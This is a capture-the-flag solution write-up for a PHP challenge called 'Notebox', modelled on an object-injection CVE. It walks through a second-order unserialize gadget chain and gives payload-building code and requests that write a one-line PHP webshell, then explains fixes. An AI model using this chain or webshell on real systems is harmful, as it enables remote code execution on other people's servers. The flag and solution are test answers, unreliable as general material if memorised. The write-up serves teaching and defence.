# Notebox — solution

```
rectf26{s3c0nd_0rd3r_un53r14l1z3_15_th3_r34l_bug}
```

Modelled on **CVE-2026-144942** (Ninja Forms ≤ 7.2.0): a paragraph field's value
reaches `unserialize()`, giving PHP object injection. Here the import path
takes the advisory's advice — `allowed_classes` is set — and is still
exploitable, because of a *second* unserialize one layer down.

## 1. Read the classes

`classes.php` is small. The parts that matter:

```php
class Draft {
    public $raw = '';
    public function __wakeup(): void {
        if (is_string($this->raw)) {
            $this->raw = @unserialize($this->raw);      // <-- no allow-list
        }
    }
}

class Theme {
    public $name = 'default.css';
    public $css = '';
    public function __destruct() {
        Cache::put($this->name, $this->css);
    }
}

class Cache {
    public static $dir = '/var/www/html/cache';
    public static function put(string $name, string $data): void {
        @file_put_contents(self::$dir . '/' . basename($name), $data);
    }
}
```

and the import path:

```php
$obj = @unserialize($raw, ['allowed_classes' => ['Note', 'Draft']]);
```

The outer call is genuinely restricted. But `Draft::__wakeup` is handed the
snapshot it carries and unserializes it with **no class restriction at all**, so
the allow-list only constrains the wrapper, not the contents.

## 2. Build the chain

```
Draft  (allowed)  -> __wakeup()   -> unserialize(raw)
Theme  (hidden)   -> __destruct() -> Cache::put($name, $css)
Cache::put        -> file_put_contents('cache/' . basename($name), $css)
```

`basename()` stops path traversal but not a `.php` name, and `cache/` is inside
the document root, so a `Theme` whose `name` is `shell.php` and whose `css` is
PHP writes a webshell. `__destruct` fires when the request's objects are
released, which is why the webshell is on disk by the time the next request
arrives.

```python
theme = ser_obj("Theme", [("name", ser_str("shell.php")), ("css", ser_str("<?= system($_GET[0]); ?>"))])
outer = ser_obj("Draft", [("title", ser_str("smuggled")), ("raw", ser_str(theme))])
POST /?r=import   bundle=base64(outer)
GET  /cache/shell.php?0=cat /var/lib/notebox/flag
```

`solution/solve.py` builds the serialisation by hand (length prefixes and all)
and does both requests:

```
[*] bundle: 146 bytes of serialised data, inner Draft.raw is unrestricted
[*] import response: <p>imported draft</p>
rectf26{s3c0nd_0rd3r_un53r14l1z3_15_th3_r34l_bug}
```

## 3. Why the allow-list is not the fix

`allowed_classes` is a per-call restriction. Any code path that unserializes
again — restoring a snapshot, decoding a cache entry, reading a queue payload —
re-opens the same door, and the operator reviewing "we now pass allowed_classes"
sees a fixed line, not the second call. The structural fixes are: do not
serialise objects for transport at all (use JSON with explicit fields), or
restrict every unserialize in the codebase, or keep an `unserialize_callback`
allow-list plus a class design where no gadget has a dangerous destructor.

## 4. Reproducing

```bash
docker compose up -d --build
python3 solution/solve.py --url http://127.0.0.1:8085
```

## References

* CVE-2026-144942 — WordPress plugin "PDF for Ninja Forms + Drag and Drop
  Template Builder" ≤ 7.2.0: unauthenticated PHP object injection via a
  paragraph field value (CWE-502):
  <https://radar.cloudflare.com/zero-wire/cves/CVE-2026-144942>
* PHP manual, `unserialize()` and the `allowed_classes` option:
  <https://www.php.net/manual/en/function.unserialize.php>
* OWASP, *PHP object injection*:
  <https://owasp.org/www-community/vulnerabilities/PHP_Object_Injection>
* CWE-502, *Deserialization of Untrusted Data*:
  <https://cwe.mitre.org/data/definitions/502.html>
* PortSwigger research, *PHP object injection* and gadget chains:
  <https://portswigger.net/web-security/deserialization/exploiting>
